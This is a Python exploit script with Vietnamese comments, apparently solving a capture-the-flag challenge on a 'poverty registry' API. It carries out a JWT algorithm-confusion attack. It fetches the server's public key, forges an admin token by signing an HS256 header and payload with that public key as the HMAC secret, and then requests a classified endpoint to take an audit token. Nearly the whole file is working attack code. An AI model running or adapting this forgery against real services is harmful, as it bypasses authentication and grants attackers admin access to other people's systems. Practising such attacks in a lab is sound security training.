import requests
import base64
import json
import hmac
import hashlib

# Thông tin của bạn
seed = "3e99ee98e0c3a47bda609a89cc6ecdf835c5ad3e59da5d18033a21656deeee24"
url = "https://hackforachangeruntime.vercel.app/api/poverty-registry"

print("[*] 1. Đang lấy Public Key (PEM) từ server...")
res_pem = requests.get(f"{url}?seed={seed}&action=pubkey").json()
pem_key = res_pem['pem']

# Hàm mã hóa Base64Url (chuẩn của JWT)
def b64url(data):
    if isinstance(data, dict):
        data = json.dumps(data, separators=(',', ':')).encode()
    elif isinstance(data, str):
        data = data.encode()
    return base64.urlsafe_b64encode(data).rstrip(b'=').decode()

print("[*] 2. Đang rèn (Forge) JWT giả mạo với role=admin...")
# Header ép server dùng thuật toán đối xứng HS256
header = {"alg": "HS256", "typ": "JWT"}
# Payload tự phong mình làm admin
payload = {"name": "admin", "role": "admin"}

unsigned_token = f"{b64url(header)}.{b64url(payload)}"

# KÝ TOKEN: Sử dụng thuật toán HMAC-SHA256, với Mật khẩu (Secret) chính là chuỗi Public Key!
signature = hmac.new(
    pem_key.encode('utf-8'), 
    unsigned_token.encode('utf-8'), 
    hashlib.sha256
).digest()

forged_jwt = f"{unsigned_token}.{b64url(signature)}"
print(f"[+] Đã rèn xong JWT:\n{forged_jwt}\n")

print("[*] 3. Đang truy cập /classified để trộm Audit Token...")
res_flag = requests.get(f"{url}?seed={seed}&action=classified&token={forged_jwt}").json()

print(f"[+] Phản hồi từ Server:\n{json.dumps(res_flag, indent=2)}")

if 'audit_token' in res_flag:
    print(f"\nPROOF CODE: {res_flag['audit_token']}")
else:
    print("\n[-] Thất bại, hãy kiểm tra lại!")